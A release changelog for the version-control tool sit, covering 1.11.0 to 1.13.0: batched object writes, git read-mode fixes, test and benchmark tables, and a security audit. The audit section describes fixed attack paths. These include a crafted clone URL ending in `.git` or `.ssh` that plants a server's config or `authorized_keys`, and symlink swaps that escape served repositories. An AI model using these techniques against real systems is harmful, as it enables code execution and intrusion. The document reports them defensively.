| | 1.12.3 | 1.13.0 |
|---|---:|---:|
| new files | 64.9 s | 7.8 s |
| re-added unchanged | 69.8 s | 0.93 s |
| all modified | 92.1 s | 15.3 s |

`git add .` takes 0.58 s for the new-file case. A one-file add is unchanged: 112.2 → 112.9 ms of CPU over 100 runs. Three changes:
- **The blobs are written as one batch** ([ADR 0018](docs/adr/0018-object-writes-in-batches.md)). Each object insert was its own autocommit statement with its own `fdatasync`, about 5 ms per file. The store now runs in patra's BATCH mode (one sync per 64 statements), and `object_db_batch_end` syncs the batch and is checked before the index transaction begins. A failed sync stages nothing, so the index never names an object not known to be on disk.
- **Staging is no longer quadratic** (`index_stage`). patra's `DELETE … WHERE path = '…'` scans the table even with the path index ([architecture 009](docs/architecture/009-patra-delete-scans-wal-syncs-per-page.md)). One delete per path made N files cost O(N²): at 4,000 new files, 3.0 s of a 3.8 s add went on deleting rows that did not exist. Past 24 paths:
  - the index is read once;
  - a path staged at the same id is left alone, and a new one is only inserted;
  - the rows that do go are deleted 24 to a statement.

  Up to 24 paths are deleted in one statement and reinserted without reading the index, which keeps the one-file add as fast as before.
- **A stored object is not compressed again** (`write_typed_object`). The existence test ran after the compression, so every object write, an unchanged file's included, compressed its bytes only to discard them.

The rest of a large add is patra's: inside the index transaction its WAL syncs once per page touched (about 1,660 for 10,000 rows), 3.7 s of a 6.3 s add under load 17. That cost and the scanning `DELETE` are filed on patra as consumer requests.

### Fixed

- **An annotated tag in a `.git/` repository named no commit.**
  - `sit log v1` said "cannot resolve 'v1'" for a loose tag and "'v1' does not name a commit" for a packed one; `diff` and `show` failed the same way.
  - `peel_tag` copied a fixed 64 hex digits and recognised a tag by its `tag ` framing, which a SHA-1 id and a packed object (stored unframed) both miss. `parse_tag_body` required 64 hex digits too.
  - Both now work at the repository's id width, and take the type from the new `read_object_kind`, which reads a git pack entry's type.
  - `resolve_commit_hash` copied 64 bytes from a 41-byte SHA-1 id; it copies the width now.

### Tests

- **Unit, 704 → 732** (`test_1130_revisions`):
  - the splitter outside braces;
  - the relative-path normalizer, `..` past the root refused;
  - the hex fold;
  - git's oldest-entry `@{N}` rule, the creation zeros excepted.
- **Integration, 734 → 844:**
  - **45**: the revision forms on a sit repository (parents, paths, tags, upper-case ids, bare `@{N}`, the empty-log and oldest-entry rules). Then in SHA-1 and SHA-256 git repositories, loose and after `git gc`, 49 revisions are compared with `git rev-parse` by object content; `log <annotated tag>` works; and the forms not read are refused.
  - **46**: path-limited log on a sit repository, the argument rules, and a shallow boundary. Then 14 path-limited logs against `git log --first-parent` over a random 40-commit history with merges, deletions and a file that becomes a directory, in both formats, loose and packed.
  - **47**: `add .` and `add <dir>`:
    - nested ignore rules and re-includes;
    - an unchanged directory writing no object;
    - removals and the ignored-directory rules;
    - symlinks, untrackable names, the 16 MiB ceiling and an unreadable file;
    - 40 files with changes, removals and additions together (the index-read path);
    - the paths and blob contents `git add .` stages in a SHA-256 repository.
  - **43b** now expects a directory to be staged.
- **Fuzz, 24 → 25 harnesses.** `fuzz_rev_syntax` (300,000 rounds) checks the splitter, the normalizer and the hex fold over inputs weighted toward the syntax's bytes. `fuzz_reflog_index` now checks that the oldest-entry branch writes an id.
- **Beyond the suite** (scratch harnesses, not kept):
  - 1,500 random revisions per object format against `git rev-parse`, and 800 more after the `:path` lookup moved onto `tree_path_find`, with no mismatch;
  - 42 path-limited logs × 4 random histories × 2 formats against `git log --first-parent`, with no mismatch.
- All of it passes plain and under `CYRIUS_POISON`, with identical poison A/B fuzz output. The integration suite was also run against a poisoned build. It shows no overwrite; its two serve RSS bounds (27a, 27c) fail there identically on a poisoned 1.12.3, from the allocator's redzones.
- **Downstream:**
  - owl builds against the 1.13.0 read bundle on its 6.6.2 pin and passes its 7 tests.
  - thoth builds on 6.6.6, `--agnos` too, with its two renames. Its suite gives the same results as with the 1.12.3 bundle; its one failure is its own check that the vendored copy is 1.6.2.
  - Both show the same four undefined-placeholder warnings as before, and no new duplicate definition.
  - sit builds for `--agnos`.

### Docs

- ADR 0018 (the batched object writes) and architecture 009 (patra's scanning `DELETE` and per-page WAL syncs). The `entries(path)` index comment no longer claims it makes the delete targeted.
- **The guide:**
  - a **Revisions** entry;
  - `log`'s paths and argument rules;
  - `add`'s directories;
  - `cat-file <rev>`.
- `sit --help` lists the revision forms, and `log` and `add` describe the new arguments. The README notes 1.13.0.
- **The roadmap:**
  - The 1.13.0 slot is gone.
  - 1.13.1 notes that `blame` should move onto `tree_path_find` (it flattens a whole tree per commit).
  - "On request" lists the revision forms left out.
  - Two upstream asks on patra, filed there as consumer requests (`docs/development/requests/2026-10-30-sit-*`): the scanning `DELETE` / `UPDATE`, and the per-page WAL sync.
  - Its line pins are re-checked.

### Performance

DCE builds of the same tree, 1.12.3 against 1.13.0. Snapshot and CSV: [`docs/benchmarks/2026-10-30-v1.13.0.md`](docs/benchmarks/2026-10-30-v1.13.0.md).

| operation, CPU ms (min of 9 alternating runs, load 7–10) | 1.12.3 | 1.13.0 |
|---|---:|---:|
| add ×100 (one file each) | 112.2 | 112.9 (+0.6%) |
| add of 1,000 paths | 586.6 | 279.5 (−52.3%) |
| commit | 1.4 | 1.4 (−2.1%) |
| status, 200 files | 6.0 | 5.9 (−0.9%) |
| log --oneline, 300 commits | 26.4 | 26.8 (+1.5%) |
| checkout 100 changed files, there and back | 42.0 | 42.2 (+0.4%) |
| clone, 100 commits | 43.1 | 42.9 (−0.4%) |
| fsck, 100 commits | 36.9 | 36.7 (−0.6%) |

The micro-benchmarks support no claim this time. At load 10–12, alternating runs of the two builds' binaries from one directory moved rows by −34% … +67% in both directions, unchanged code included (`delta-tree-2000` +67%, `hex_prefix_valid` +67%, `tree_entry_name_valid` −35%). The long rows agree within ±2%: ed25519 sign and verify, `is_ignored`, `patra-open-close`. The CSV records them with that caveat.

## [1.12.3] — 2026-10-30 — cyrius 6.7.18 and cmdit 1.5.0: three upstream asks arrive

A toolchain and dependency refresh. cyrius goes from 6.7.15 to 6.7.18 and cmdit from 1.4.0 to 1.5.0. sit's source is unchanged except the generated version string. Three of the asks the 1.12.2 audit filed upstream arrive with the refresh:
- sankoch's bit reader: a git-mode read and a ref push now keep nothing;
- sandhi's `Content-Length` copy: a request with a body now keeps nothing in the accept loop;
- cmdit's completion scripts (L11): file names now complete whole.

The folds that touch sit's data path were A/B'd against 1.12.2, and so was the compressed output itself. No on-disk change, no new surface.

### Changed

- **cyrius 6.7.15 → 6.7.18.** The folded layers:

  | layer | 6.7.15 | 6.7.18 |
  |---|---|---|
  | sankoch | 2.8.7 | 2.8.9 |
  | patra | 1.16.5 | 1.16.6 |
  | sigil | 3.13.12 | 3.13.15 |
  | sandhi | 1.13.1 | 1.13.7 |
  | bayan | 1.9.0 | 1.11.1 |
  | sakshi | 2.5.10 | 2.5.10 (unchanged) |
- **cmdit 1.4.0 → 1.5.0.** It is still the one git dependency. `cyrius.lock` was re-pinned from scratch, since `cyrius deps` keeps an old commit pin beside a new one.

### Fixed — through the dependencies

- **A git-mode read kept 32 B per object, and a ref push 32 B per commit it walked.** sankoch's batch inflate took its 32-byte bit reader from a heap that never frees, on every call. sankoch 2.8.9 keeps the reader on the decoder's stack, and batch deflate's 40-byte writer too. Measured with the integration probes, 1.12.2 against 1.12.3:
  - a loose or packed read in git mode, per object: 32 → 0 B;
  - a refused or accepted ref push over 300 commits: 9,568 → 0 B.
- **`sit serve` kept 16 B per request with a body.** sandhi's accept loop read `Content-Length` through a copy onto the global heap, and so did the CL+TE guard that sit's `--tls` loop also calls. sandhi 1.13.2 reads both values in place. Measured both ways, 1.12.2 against 1.12.3:
  - the framing calls the accept loop makes on such a request, 100 times in the push probe: 1,600 → 0 B;
  - one plain `sit serve` under 200,000 `POST /sit/v1/objects/…` requests with a 64-byte body (each refused with 400), RSS growth: 2,048 → 0 KB.
- **Shell completion split file names and fish completed none (L11).** The bash script built `COMPREPLY` from an unquoted `$(compgen -f …)`, so `my file.txt` came back as `my` and `file.txt`. fish's global `-f` turned file completion off after every command, though 1.9.0 promised "command names, then files". cmdit 1.5.0 reads one candidate per line and turns files back on after a command.

### Security — through the toolchain

6.7.18 fixes 13 advisories, CYRIUS-2026-0038 to 0050. These reach sit:
- **CYRIUS-2026-0042: nameConstraints were ignored in X.509 chain verification.** With `http.sslVerify` on (1.6.0, opt-in), a name-constrained intermediate CA chaining to a trusted root could issue a leaf for any host, and sit's https client accepted it. TOFU, the default, never consults a CA chain.
- **Native TLS hardening, on both of sit's TLS paths** (`sit serve --tls` and the https client):
  - a flood of KeyUpdate records from the peer is now refused;
  - abandoned traffic secrets are zeroed;
  - `x509_parse_into` no longer over-reads one byte of a peer's certificate.

The rest are off sit's path. sit serves on one thread, so it never shares a ChaCha20-Poly1305 lane (0040). It calls no async DNS (0038), `ws_*` (0043), `http_get` (0049), `file_write_atomic` (0047), bayan PDF (0045) or HPACK (0044).

### Verified — the data path

Every object passes through sankoch's batch deflate on write and its batch inflate on read, and 2.8.9 changed both. So this was proven, not inferred from the changelog:
- **`zlib_compress` output is byte-identical** under sankoch 2.8.7 and 2.8.9, for five inputs from 6 B to 5 MiB. Two of them are compressible and cross the 1 MiB block boundary, the shape of the 1.3.5 corruption. Every input round-trips under each.
- **Each build reads what the other wrote.** The same five files were committed by a 1.12.2 build and by a 1.12.3 build. Each repository was read by both builds, loose and again after `sit gc`: 40 of 40 reads byte-exact, and `fsck` clean in all eight runs.
- **patra 1.16.6** refuses a negative BYTES / TEXT length at the write, and a stored negative length now reads as -1 and `PATRA_ERR_PAGE`. sit never writes one, and `db_object_read_raw` already treats both answers as a failed read. No format change.
- **sigil 3.13.15** pools its crypto lanes and enforces nameConstraints. sit's surface is `hash_data`, the hex helpers, `ed25519_*`, `pem_decode_certs` and `tls_native_*`. It is unchanged in arity, and the signed-commit, http and https smokes pass.

### Tests

- **Integration, 731 → 734.**
  - **38g** asserts that bash completes `my file.txt` as one candidate, and that the fish script completes files after a command. Both fail on 1.12.2.
  - **Sections 29 and 30 now bound the probes at 0 B**, down from sankoch's 32 B per inflate (29) and 9,600 B per push (30).
  - **30c** runs a request with a body through sandhi's framing calls in `serve_push_probe.cyr`, and asserts it keeps nothing. Built at 6.7.15, the probe measures 1,600 B over 100 requests.
- **Unit 704, fuzz 24 harnesses, unchanged.** All pass, plain and under `CYRIUS_POISON`, with identical poison A/B output.
- **Downstream:**
  - owl builds against the 1.12.3 read bundle on its own cyrius 6.6.2 pin and passes its 7 unit tests.
  - thoth builds on 6.6.6, `--agnos` too, with its two vendoring renames.
  - Both give the same four undefined-placeholder warnings and output size as against 1.12.2's bundle.
  - sit itself builds for `--agnos`.

### Docs

- **The roadmap drops the three upstream asks that shipped:** sankoch's bit reader, sandhi's `content_length`, and cmdit's completion scripts. 1.15.2 now waits only on sankoch 2.9.1's match-finder, gated on byte-identical output as this release was.
- **The guide** says what completion completes, file names whole.

### Performance

DCE builds of the same source, 1.12.2 at cyrius 6.7.15 against 1.12.3 at 6.7.18. Snapshot and CSV: [`docs/benchmarks/2026-10-30-v1.12.3.md`](docs/benchmarks/2026-10-30-v1.12.3.md).

| operation, CPU ms (min of 9 alternating runs, load 3–6) | 1.12.2 | 1.12.3 |
|---|---:|---:|
| add ×100 | 104.2 | 102.5 (−1.7%) |
| commit | 1.2 | 1.2 (−0.8%) |
| status, 200 files | 5.2 | 5.1 (−1.6%) |
| log --oneline, 300 commits | 22.9 | 22.9 (0.0%) |
| checkout 100 files, there and back | 38.2 | 37.9 (−0.9%) |
| clone, 100 commits | 36.4 | 36.7 (+1.0%) |
| fsck, 100 commits | 31.0 | 31.7 (+2.1%) |

- **No operation moved beyond ±2.1%.** This table's fixture differs from 1.12.2's, so compare its columns with each other, not with that table.
- **Micro-benchmarks:** the zlib rows are 0.6–3.6% faster. Every row above 1 µs is within ±4%, except `pack-chain-50-warm` (+6.6%). The sub-microsecond validators moved by −8% … +9%, near the 1.3 µs timer floor.

## [1.12.2] — 2026-10-20 — closing 1.12.x: a P(-1) audit of everything since 1.7.6

The last 1.12.x patch: the P(-1) hardening and closeout pass that 1.8.0 through 1.12.0 shipped without. Five independent reviews covered the new surfaces: packs, gc and the store lock; serving and URLs; the 1.8–1.12 local write paths; the `.git/` read path; and external advisories. Two more findings came from the closeout's own refactor. Each of the 38 was reproduced against 1.12.1:
- **3 HIGH:** 2 fixed, 1 partly fixed.
- **9 MEDIUM:** 6 fixed, 1 partly fixed, 2 deferred.
- **26 LOW:** 17 fixed, 3 partly fixed, 6 deferred.

No CRITICAL. An independent review of the finished fix diff then found seven mistakes in the first cut (K3–K9), all fixed before release:
- the lock file's `O_NONBLOCK`, which agnos's stdlib does not name, broke the `--agnos` build of sit and of thoth's bundle;
- two routes S4's fix missed: a two-hop ref link, and a `refs/heads` linked into another repository;
- G5's fix missed one long alternates line, and the newly sanitizing `eprint3` copied every message to the heap;
- gc no longer swept an `.idx` whose `.pack` was gone;
- a counter booked an object that failed to verify as written;
- the reflog rewriters lacked the identity check L6 gave appends;
- a FIFO at a refs directory still hung fsck.

The full report is [`docs/audit/2026-10-20-1.12.2-audit.md`](docs/audit/2026-10-20-1.12.2-audit.md). The toolchain stays at cyrius 6.7.15, and there is no new surface.

### Security — reaching outside the repository (HIGH)

- **A clone could name its directory `.git` (X1 / S2).** The target was the URL's last segment. `sit clone http://host/x/.git` wrote the server's tree into `./.git`, `config` included, so the next `git status` in that directory ran the server's `core.fsmonitor`. `/x/.sit` planted a sit repository the same way, and `/x/.ssh` from `~` would have planted `authorized_keys`.
  - A segment that is `.`, `..`, or spells `.git`, `.sit` or `.ssh` is now passed over for the one before it, as git names a clone of `…/proj/.git` "proj". Spellings count in any case, with HFS-ignorable codepoints, or as an NTFS short name.
  - A target that spells one, given or derived, is refused. `.` still fills an empty directory.
  - The spelling check is `name_spoofs_dotdir`, now shared with tree entry names.
- **`status`, `diff` and the API read through a symlinked directory (G1 / X4).** With a tracked `d/f.txt` and `d` replaced by a link elsewhere, `sit diff` printed the outside file. So did owl's `sit_diff_path` and thoth's `sit_repo_status`, for any checkout that ships the link. Worktree reads now ask `wt_readable`, which refuses a path with a symlinked directory above it. Status reports the file deleted, as git does, on both backends.
- **`sit serve --repos` checked a name once (S3 / X3).** After a repository's first request, its cached path, store handle and lock descriptor were trusted. A directory swapped for a symlink then served, and took pushes into, a repository outside `<dir>`, and a gc there ran mid-request.
  - Every request now re-checks its repository (`_serve_repo_kept`: at most 17 `lstat`s, nothing allocated), which must also be the same directory by device and inode. Otherwise the server resolves it afresh, with a new handle and lock.
  - That also covers a repository replaced by another real directory, such as one restored from a backup.
  - **Partly fixed:** a swap between the check and the opens within one request still races. The `openat`-relative walk that closes it is roadmapped for 1.13.2.

### Fixed — data loss with exit 0

- **`fsck --prune` deleted the old parent of a commit it kept (L1 / X2a).** A dangling commit past the window was judged by its own date even with a kept commit or a tag on top of it. That left the kept one with a hole, and fsck reported `missing` from then on. Whatever a kept dangling object reaches is now kept, of any type, as git's prune keeps what a recent object reaches.
- **`fsck --prune` ran beside fetches and pushes (X2b).** Under the shared lock it deleted objects that had arrived but that no ref named yet. It now takes the store lock exclusively, as `sit gc` does, and refuses while a command or a request is in progress. **Partly fixed:** a served push spans requests; a receive-side connectivity check is roadmapped for 1.13.2.
- **An unreadable ref was not a root (L2).** A branch, stash ref, refs directory or reflog that existed but could not be read was taken as absent, and `--prune-now` deleted what it named. The roots are now found by `lstat`. One that exists and cannot be read is named on stderr, and `--prune` refuses while there is one. That covers a reflog past `read_file_heap`'s 64 MiB too (L5). The MERGE_HEAD / CHERRY_PICK_HEAD / REVERT_HEAD / REBASE_ORIG guards ask `lstat` as well.
- **`sit stash` overwrote an edit it could not read (L3).** A tracked file the user could not read was recorded as deleted, then HEAD's copy replaced it. Presence is now `lstat`'s answer, so 1.6.4's "cannot save … — nothing stashed" refusal runs.
- **gc deleted the only good copies of a pack's objects (P1).** When gc produced a pack named like one already there, it kept that pair unverified and deleted its own. An `.idx` whose `.pack` was gone, or a pack damaged beside good rows, lost every object in it. gc now renames its verified pair over the old one.
- **An unreadable `.sit/refs/stash` was "no stash entries" (L4).** The next `sit stash` then replaced it. Push, list and pop now refuse.
- **`reflog expire` / `delete` lost concurrent appends (L6).** An append waiting on the log's lock wrote into the file the rewrite renamed away: 30 of 150 entries were lost in a stress run. `sf_append_locked` is now sit's own, and checks that the locked file is still the one at the path. 150 of 150 kept.

### Fixed — serving

- **An evicted repository was served from its old pack list (S1 / P2).** Past 64 repositories, one evicted, then gc'd, answered 404 for its packed objects, and clones failed until a restart. Every store session now compares the store file's identity with the last session's, handle or not, and forgets that repository's pack list on a change.
- **One repository's lock stalled the whole server (X6).** The loop waited on the locked repository: 3.7 s for an unrelated repository's request, under a 4 s lock. Under `--repos` a repository whose store a gc holds now answers 503 at once.
- **Packs and refs linked in from elsewhere were served (S4).** A served repository's `.sit/packs/*`, `refs/heads/*` or `refs/heads` itself linked into another repository published that one's history. `sit_packs` now lists regular files only. The refs walk enters only real directories, and follows a ref link only to a regular file inside the refs tree through real directories.
- **A file:// remote's lock could hang a clone (P5).** It was waited on for ever, and a FIFO raced in after the `lstat` hung the open. It is now opened non-blocking and checked on the descriptor, and waited on for 60 s, then refused.
- **On agnos a command started during gc ran without the lock (P11).** flock cannot block there. The wait now polls.
- **One `--require-auth` token authorizes pushes to every repository a `--repos` server serves (X7).** This was never written down. ADR 0017 and the guide now say so.

### Fixed — correctness

- **`sit log` and `sit show` followed a merge's last parent (G3).** The mainline vanished from `log`, and `show` diffed a merge against the merged-in branch. `parse_commit_body`'s single-parent slot is now the first parent. Only those two commands read it.
- **A stale MERGE_MSG titled a later merge (L7).** It was left behind by a merge abandoned by removing MERGE_HEAD. A conflict stop without `-m` now clears it, and so does every commit.
- **`sit stash pop` on an unborn branch segfaulted (L8, 1.8.0).** It is now refused, and the entry kept.
- **In git mode `@{<time>}` skipped a reflog line with no message (L9).** git omits the tab when the message is empty.
- **`sit show` printed a gitlink's commit object as file content (G6).** It now prints `Subproject commit <id>`, as git does.
- **gc's refusal printed garbage for the object's id (P3)**, read from a stack frame that was gone.
- **gc left a `.pack` without its `.idx` when killed between the two (P4).** No later gc saw it. gc now removes any pack file without a regular-file partner.
- **gc reported write failures as objects that "do not verify" (P8).**

### Fixed — memory and time

- **`sit add` of many paths (L10).** Argument scanning was quadratic: 9.9 s for 10,000 paths, now 0.49 s. Every file's bytes and two working buffers per object were kept until exit: 40 × 15 MB files peaked at 1,785 MB, now 52 MB. `write_typed_object`'s buffers are freelist memory now, for every command. **Partly fixed:** the per-row index update remains, roadmapped with 1.13.0's `add <dir>`.
- **Every `sit_repo_open` in git mode kept `.git/config` and the alternates file (G5).** 300,000 missing alternates cost 13.5 MB and as many warnings per open. They are now freelist reads, and at most 64 alternates lines are looked at.
- **Every packed-object lookup asked every pack (P6).** The pack that answered last is now asked first, as git mode's reader does. **Partly fixed:** a store of one object per pack is still quadratic.
- **The alternates warning printed a repository's bytes raw (G2 / X5).** `eprint3` now writes its middle argument display-safe, so every caller's message is safe: nearly all of them pass a path or name from outside.

### Changed — closeout

- **One commit builder (K2).** `build_commit_signed`, `build_merge_commit_signed` and `build_octopus_commit` were three copies of the same 55 lines, and had drifted. Two would have written an unsigned commit if signing failed; signing cannot fail today, but a commit asked to be signed must never be written unsigned. The octopus copy doubled a message's trailing newline. All three now call `build_commit_object`. Every commit and tag body is byte-identical to 1.12.1's, except an octopus message ending in a newline.
- **One identity (K1).** Commits, tags and the reflog share `commit_ident`. The reflog took the identity raw, so `<` or `>` in a name made a person field the commit never had.
- **Dead code:** `index_upsert`, without callers since 1.12.1, is removed. The floor unreachable from `main` is 22 functions:
  - the public `sit_*` API and its helpers and resets (`_api_enter` / `_api_leave`, `_sit_*_in`, `store_repo_reset`, `index_db_reset`, `_git_objdirs_reset`, `_dbc_reset`, `_git_pack_forget_last`);
  - the `build_commit` / `build_merge_commit` wrappers;
  - `is_ignored` and `_git_apply_delta`;
  - `sf_read_all` and `sf_stat`.
- **A stale doc comment above `cmd_show`, and an orphaned one in `index.cyr`, are fixed.** The roadmap's line pins are re-checked: 19 had moved, and `add -f`'s no longer applies (1.12.1 takes it anywhere).

### Deferred (roadmap)

- **1.13.2 (hardening):**
  - the `openat`-relative `--repos` walk (S3's remaining race);
  - a connectivity check before a served ref moves (X2c);
  - reflogs past 64 MiB (L5);
  - a lower tree-expansion ceiling for status (G4).
- **1.13.0:** upper-case hex ids (G7) and bare `@{N}` (G8), with the resolver work. **1.15.1:** gc's per-commit memory (P9), a depth-aware delta base cache (P10), and one object per pack (P6's remainder).
- **S5, `--repos`'s ~4.4 KB per store reopen:** 4,112 B of it is sit calling `patra_init()` on every open, against patra's "once, before use". That fix is roadmapped for 1.13.2. The other 136 B is the WAL path `patra_open` keeps.
- **Upstream asks, filed 2026-10-20:**
  - patra, two issues in its `docs/development/issues/`: the WAL path `patra_open` keeps, and `O_CLOEXEC` on its descriptors (P7);
  - cmdit, on its roadmap: completion scripts that keep file names whole, and fish file completion (L11).

### Docs

- ADR 0017 gains a 1.12.2 amendment (re-checks, 503, the token's scope, why eviction keeps the mappings of live packs: 2 per packed repository) and ADR 0016 one (the same-name pack, orphan sweep). Architecture 008 describes the polling, bounded waits and `--prune`'s lock, and architecture 007 the four new cases of its rule.
- CLAUDE.md gains two rules: worktree reads ask `wt_readable`, and a name derived from outside data is checked every time it is used. The guide covers the 503, the token's scope, clone naming, symlinked directories in status, and first-parent `log`.

### Performance

DCE builds, cyrius 6.7.15, a quiet host (load about 3 on 16 cores, the first since 1.7.x). Snapshot and CSV: [`docs/benchmarks/2026-10-20-v1.12.2.md`](docs/benchmarks/2026-10-20-v1.12.2.md).

| operation, CPU ms (min of 9 alternating runs) | 1.7.6 | 1.11.0 | 1.12.1 | 1.12.2 |
|---|---:|---:|---:|---:|
| add ×100 | 100.8 | 110.4 | 111.3 | 112.2 |
| commit | 1.5 | 1.5 | 1.6 | 1.5 |
| status, 200 files | 5.5 | 5.6 | 5.7 | 5.7 |
| log --oneline, 300 commits | 23.6 | 23.9 | 24.2 | 23.8 |
| checkout 100 files, there and back | 66.4 | 68.3 | 68.6 | 67.8 |
| clone, 100 commits | 44.0 | 45.1 | 45.4 | 45.0 |
| fsck, 100 commits | 43.3 | 42.9 | 43.3 | 42.6 |

- **1.12.1 → 1.12.2:** no path got slower.
- **Since the last closeout:** only `add` moved beyond noise, by about 0.11 ms per invocation. All of it had arrived by 1.10.1: 1.9.0's cmdit dispatch, then 1.10.0's store lock.
- **The 1.11.0 table, re-taken here on a quiet host, holds no change beyond −2.2% … +1.6%.** Its −23% on `status` was the host.
- **`--repos` re-checks:** within the noise of server CPU per request: `GET /refs` +0.0 / +12.5 µs over two runs at load 13–15, against a clock resolution of 2.5 µs.
- **Micro-benchmarks:** no regression against 1.7.6. Code unchanged since then moved by −1% to −22% between alternating runs, which is the noise floor at load 3–12.

### Tests

- **Unit, 681 → 704:**
  - `test_1122_closeout` covers `name_spoofs_dotdir`, clone naming and reserved targets, and reflog lines with no tab or with CRLF.
  - The serve refs walk lists an in-tree ref link, but not one that leaves the tree: absolutely, by `..`, or through a linked directory.
  - The first-parent slot is now asserted as the first parent.
- **Integration, 684 → 731 (section 44).** 36 of its 47 assertions fail on 1.12.1. It covers:
  - clone naming;
  - status and diff under a symlinked directory, on both backends;
  - the alternates warning and its line cap;
  - prune keeping an old parent, and refusing while the store is open elsewhere;
  - an unreadable ref, an unreadable edited file, an unreadable stash ref (each skipped as root);
  - MERGE_MSG;
  - pop on an unborn branch;
  - first-parent `log` and `show`;
  - a gitlink in `show`;
  - a git reflog line with no message;
  - a 66-repository `--repos` server through eviction plus gc, a symlink swap, linked packs, refs and `refs/heads`, and a held lock;
  - gc over an `.idx` whose `.pack` is gone, and the sweep of a lone `.pack` or `.idx`.
- **Fuzz, 23 → 24 targets:** `fuzz_clone_names` drives clone naming and the reserved-target check over paths dense in dots, slashes and the letters of `.git` / `.sit` / `.ssh`, and `_reflog_line_ts` over random lines.

## [1.12.1] — 2026-10-20 — `sit add` takes every path it is given

### Fixed

- **`sit add a.txt b.txt` staged `a.txt` and silently ignored `b.txt`.** `cmd_add` read one path, `argv(2)` (or `argv(3)` after `-f`), and every argument after it was dropped without a word, so a user who listed several files believed they were all staged. It now takes every path, in two passes:
  - Each path is first checked as one path always was: normalised, valid, not ignored (unless `-f`), not through or at a symlink, readable, and under the blob ceiling. If any fails, the command says why, adds "nothing was staged", and writes nothing: no object, no index row.
  - Then the blobs are written, and every path is staged in **one index transaction** (`index_upsert_many`), so a write that fails part-way stages none either.
- `-f` may come anywhere on the line (`sit add x.log b.txt -f`). A path given twice, or as `./a.txt` beside `a.txt`, is staged once.
- A directory is refused by its kind ("is a directory — name its files"). Before, it was refused by accident, with a message that depended on the filesystem: on tmpfs `lseek` failed ("cannot stat file"), and on ext4 it returned a huge size ("file too large"). Adding a directory's files is roadmapped for 1.13.0.
- The usage line reads `add [-f] <path>...`.

### Tests

- **Integration, 668 → 684:** section 43 covers an unreadable path among good ones and an ignored path among good ones (nothing staged, no object written), a directory, several paths with a duplicate staged once and committed together, `-f` after the paths, and the usage errors. On the 1.12.0 source, 11 of its 16 assertions fail.

## [1.12.0] — 2026-10-20 — `.git/` CLI parity: status, log, diff, show, reflog, `@{N}`, short ids

The 1.12.0 minor. The read-only commands work on an existing git repository (SHA-1 or SHA-256), checked against git itself, and git trees are read as git wrote them. sit still writes nothing in a git repository. The toolchain stays at cyrius 6.7.15. Amendments to [ADR 0011](docs/adr/0011-git-read-mode.md) and [ADR 0009](docs/adr/0009-public-api-contract.md).

### Added — read-only commands on a `.git/` repository

`status`, `log`, `diff`, `show`, `reflog` and `cat-file` open a git repository when there is no `.sit/` (`cli_read_repo`). Through 1.11 only `cat-file` and the library did.

- **`sit status`** compares HEAD against the working tree. It shares `compute_status_records` with `sit_repo_status`, so the command and the library never disagree. git's index is not read: a change staged with `git add` shows as a change, and the output says so.
- **`sit diff [<commit>]`** compares that commit, HEAD by default, with the working tree. Untracked files are left out, as `git diff HEAD` does. `--staged` is refused, because it needs git's index.
- **`sit log`** (with `--graph`), **`sit show`** and **`sit reflog`** read git's history and logs at the repository's id width. `reflog expire` / `delete` are refused.
- **`<ref>@{N}` and `@{<time>}`** are read from `.git/logs/`, which has the same line format at the repository's width.
- **Short ids** are resolved over loose objects and every pack index, alternates included.

### Fixed — reading git trees as git wrote them (R2)

The read path applied the checkout rules, so `sit_repo_status` (owl, thoth) called many files untracked where `git status` is clean:
- `parse_tree` kept only `100644` / `40000`, so executables, symlinks and every submodule's files read as untracked.
- It dropped names that are only unsafe to *write* on some filesystem (`aux.c`, `a:b.txt`, a trailing dot).
- `objects/info/alternates` was never read, so every file of a `git clone --shared` read as untracked.

In a `.git/` repository:
- Every mode git writes is kept, and only names no reader can use are dropped: empty, `.`, `..`, `.git` in any case, or containing `/`.
- A symlink is compared by its target. A file replaced by a symlink or a directory is modified, and so is a flipped executable bit (git's `core.fileMode`).
- A gitlink is neither compared nor walked into. An untracked directory holding a `.git` is listed once, as `dir/`.
- Alternates are followed for loose objects, packs and short ids, chained as git chains them, up to 6 directories. A missing one is said once and skipped.

sit's own trees keep the strict rules. The mode-aware compare reaches `sit_repo_status` for both backends: a symlink or a directory where a sit-tracked file was is modified.

### Fixed — object ids at the repository's width

The read commands copied a fixed 64 bytes per id (`_id_dup` now copies `_id_hexlen()`). On a SHA-1 id that read past the 41-byte string. `sit log` printed 24 stray bytes after every commit id, and the graph's parent copies carried garbage.

### Docs

- ADR 0011 is amended (the CLI, R2, alternates) and ADR 0009 is amended (`sit_repo_status` reads modes).
- CLAUDE.md: a rule that sit writes nothing in a `.git/` repository and that read paths take id widths from `_id_hexlen()`.
- The guide's git read-mode entry lists the commands and their limits, and the README notes 1.11.0 and 1.12.0.
- **Roadmap.** The 1.12.0 slot is done, and no minor is slotted after it. New unscheduled item: git's index in read mode, which would give `.git/` repositories sit's staged / unstaged split.

### Tests

- **Unit, 650 → 681:** `test_1120_git_parity` covers the readable-mode and name rules, `parse_tree` keeping a `.git/` tree's executable, gitlink and symlink at both id widths while a sit tree keeps only the plain file, `_id_dup`, and reflog `@{N}` / `@{<time>}` at width 40 (and refusing it at 64).
- **Integration, 600 → 668:** section 42 runs in a SHA-1 and a SHA-256 repository with an executable, a symlink, a submodule, odd names and a packed part, against git:
  - status clean, and after a mode flip, a link retarget, an edit, a deletion, untracked files and a nested repository
  - `diff` hunks against `git diff`
  - `log` against `git rev-list`, `show --stat` against `--numstat`, and `show`'s hunks
  - `HEAD@{0,1,3}`, `<branch>@{1}` and `reflog`, against `git rev-parse`
  - short ids of loose and packed commits and blobs
  - a `--shared` clone with no objects of its own, and a missing alternate
  - nothing written: no `.sit/`, seven write commands refused, git's status untouched
  - the library's status clean on the same repository
- **Fuzz:** `fuzz_parse_tree` seeds every mode git writes, and checks that what each backend keeps passes that backend's rules.

No performance claim: the changes are on correctness paths. Status now does one `lstat` per tracked file where it opened it.

## [1.11.0] — 2026-10-20 — serving many repositories: `sit serve --repos`, base-path URLs, gc on a served repository

The 1.11.0 minor: one `sit serve` for many repositories, clients that reach them by URL path, and the per-repository state that makes it work in one process. The toolchain stays at cyrius 6.7.15. Decision record: [ADR 0017](docs/adr/0017-serving-many-repositories.md).

### Added — `sit serve <dir> --repos`

- Serves every sit repository under `<dir>`: a request for `/<name>/sit/v1/…` goes to `<dir>/<name>`, and names may be nested (`team/beta`). Each segment must be letters, digits, `.`, `_` and `-`, not starting with `.`. That allows at most 16 segments and 1,024 bytes, and makes `..` impossible.
